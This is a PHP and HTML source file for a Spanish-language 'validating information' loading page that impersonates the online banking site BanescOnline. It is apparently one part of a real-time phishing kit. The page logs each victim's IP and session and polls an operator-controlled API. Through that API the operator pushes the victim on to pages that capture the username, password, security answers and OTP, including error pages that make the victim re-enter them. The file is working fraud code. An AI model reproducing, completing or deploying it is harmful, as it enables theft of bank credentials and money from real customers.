<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En espera',
        'destino' => 'carga',
        'paso_carga' => 'usuario',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

function resolverPasoCarga($pasoEntrada, $destinoActual, $estadoActual)
{
    $p = strtolower(trim((string)$pasoEntrada));
    if ($p === 'clave' || $p === 'credenciales' || $p === 'password' || $p === 'contrasena' || $p === 'contraseña') {
        return 'clave';
    }
    if ($p === 'preguntas' || $p === 'seguridad' || $p === 'respuestas') {
        return 'preguntas';
    }
    if ($p === 'usuario' || $p === 'user' || $p === 'index') {
        return 'usuario';
    }

    $d = strtolower(trim((string)$destinoActual));
    $e = strtolower(trim((string)$estadoActual));

    if (strpos($d, 'preguntas') !== false || strpos($e, 'pregunta') !== false) {
        return 'preguntas';
    }
    if (strpos($d, 'clave') !== false || strpos($e, 'clave') !== false || strpos($e, 'credencial') !== false) {
        return 'clave';
    }
    return 'usuario';
}

$pasoQuery = trim((string)($_GET['paso'] ?? ''));
if ($pasoQuery !== '') {
    $s['paso_carga'] = resolverPasoCarga($pasoQuery, $s['destino'] ?? 'carga', $s['estado'] ?? '');
} elseif (empty($s['paso_carga'])) {
    $s['paso_carga'] = resolverPasoCarga('', $s['destino'] ?? 'carga', $s['estado'] ?? '');
}

function obtenerTextoPorPaso($paso)
{
    $p = strtolower(trim((string)$paso));
    if ($p === 'clave') {
        return 'Validando credenciales... Por favor espere...';
    }
    if ($p === 'preguntas') {
        return 'Validando respuestas de seguridad... Por favor espere.';
    }
    return 'Validando usuario... Por favor espere...';
}

$mensajeCarga = obtenerTextoPorPaso($s['paso_carga']);
guardarSesiones($sesiones);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8"/>
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no"/>
  <title>BanescOnline — Validando información</title>
  <style>
    * { box-sizing: border-box; -webkit-tap-highlight-color: transparent; }
    html, body {
      margin: 0; padding: 0; width: 100%; height: 100%; min-height: 100vh;
      background-color: #ffffff; color: #3d423f;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
    }
    .pantalla-carga {
      position: relative; width: 100%; min-height: 100vh; background-color: #ffffff;
      display: flex; flex-direction: column; align-items: center; justify-content: center; padding: 24px;
    }
    .loader-bloque {
      display: flex; flex-direction: column; align-items: flex-start;
      width: 310px; max-width: 88vw;
    }
    .centro-marca {
      position: relative;
      width: 100%;
      height: 104px;
      display: flex;
      align-items: center;
      justify-content: center;
      margin-bottom: 6px;
    }
    .aro-giratorio {
      position: relative;
      width: 94px;
      height: 94px;
      border-radius: 50%;
      border: 1.5px solid transparent;
      border-top-color: #8c9398;
      border-right-color: #c7ccd1;
      display: flex;
      align-items: center;
      justify-content: center;
      animation: girar 1.35s linear infinite;
    }
    .logo-svg {
      width: 48px;
      height: 44px;
      animation: contrarotar 1.35s linear infinite;
    }
    .barra-verde-track {
      position: relative;
      width: 100%;
      height: 3px;
      background-color: #e6ece8;
      border-radius: 1px;
      overflow: hidden;
    }
    .barra-verde-progreso {
      position: absolute;
      top: 0; bottom: 0; left: 0;
      width: 42%;
      background-color: #167a3b;
      animation: deslizar-barra 1.4s ease-in-out infinite;
    }
    .texto-estado {
      margin: 12px 0 0;
      text-align: left;
      font-size: 13px;
      line-height: 1.4;
      color: #454a47;
      font-weight: 500;
    }
    @keyframes girar { to { transform: rotate(360deg); } }
    @keyframes contrarotar { to { transform: rotate(-360deg); } }
    @keyframes deslizar-barra {
      0% { left: -42%; width: 42%; }
      50% { left: 30%; width: 52%; }
      100% { left: 100%; width: 42%; }
    }
  </style>
</head>
<body>
  <main class="pantalla-carga" aria-live="polite" aria-busy="true">
    <div class="loader-bloque">
      <div class="centro-marca" role="status" aria-label="Cargando">
        <div class="aro-giratorio">
          <svg class="logo-svg" viewBox="0 0 64 58" aria-hidden="true">
            <path d="M12 36 C15 48, 43 49, 51 35" fill="none" stroke="#d32f2f" stroke-width="6.5" stroke-linecap="round"/>
            <circle cx="38" cy="14" r="7.5" fill="#2e7d32"/>
            <circle cx="22" cy="31" r="7" fill="#1a3c8b"/>
            <circle cx="34" cy="27" r="9" fill="#d32f2f"/>
          </svg>
        </div>
      </div>
      <div class="barra-verde-track" aria-hidden="true">
        <div class="barra-verde-progreso"></div>
      </div>
      <p id="texto-carga" class="texto-estado"><?php echo htmlspecialchars($mensajeCarga, ENT_QUOTES, 'UTF-8'); ?></p>
    </div>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const textoCargaEl = document.getElementById('texto-carga');
      const destinos = {
        'index': `index.php?sid=${encodeURIComponent(sid)}`,
        'index_err': `index.php?sid=${encodeURIComponent(sid)}&error=1`,
        'preguntas': `preguntas.php?sid=${encodeURIComponent(sid)}`,
        'preguntas_err': `preguntas.php?sid=${encodeURIComponent(sid)}&error=1`,
        'clave': `clave.php?sid=${encodeURIComponent(sid)}`,
        'clave_err': `clave.php?sid=${encodeURIComponent(sid)}&error=1`,
        'otp': `otp.php?sid=${encodeURIComponent(sid)}`
      };

      function aplicarTextoPorPaso(paso) {
        if (!textoCargaEl || !paso) return;
        const p = String(paso).toLowerCase().trim();
        if (p === 'clave' || p === 'credenciales' || p === 'password') {
          textoCargaEl.textContent = 'Validando credenciales... Por favor espere...';
        } else if (p === 'preguntas' || p === 'seguridad') {
          textoCargaEl.textContent = 'Validando respuestas de seguridad... Por favor espere.';
        } else {
          textoCargaEl.textContent = 'Validando usuario... Por favor espere...';
        }
      }

      const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
      const consultarEstado = () => {
        fetch(`api.php?action=estado&sid=${encodeURIComponent(sid)}&t=${Date.now()}`, { cache: 'no-store' })
          .then(r => r.json())
          .then(data => {
            if (!data || !data.ok) return;
            if (data.paso_carga) {
              aplicarTextoPorPaso(data.paso_carga);
            }
            const dest = String(data.destino || 'carga');
            if (dest !== 'carga' && destinos[dest]) {
              window.location.replace(destinos[dest]);
            }
          })
          .catch(() => {});
      };

      latido();
      consultarEstado();
      setInterval(latido, 8000);
      setInterval(consultarEstado, 1500);

      const salida = () => {
        const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
        if (navigator.sendBeacon) navigator.sendBeacon(url, '');
        else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
      };
      document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
      window.addEventListener('pagehide', salida);
    })();
  </script>
</body>
</html>
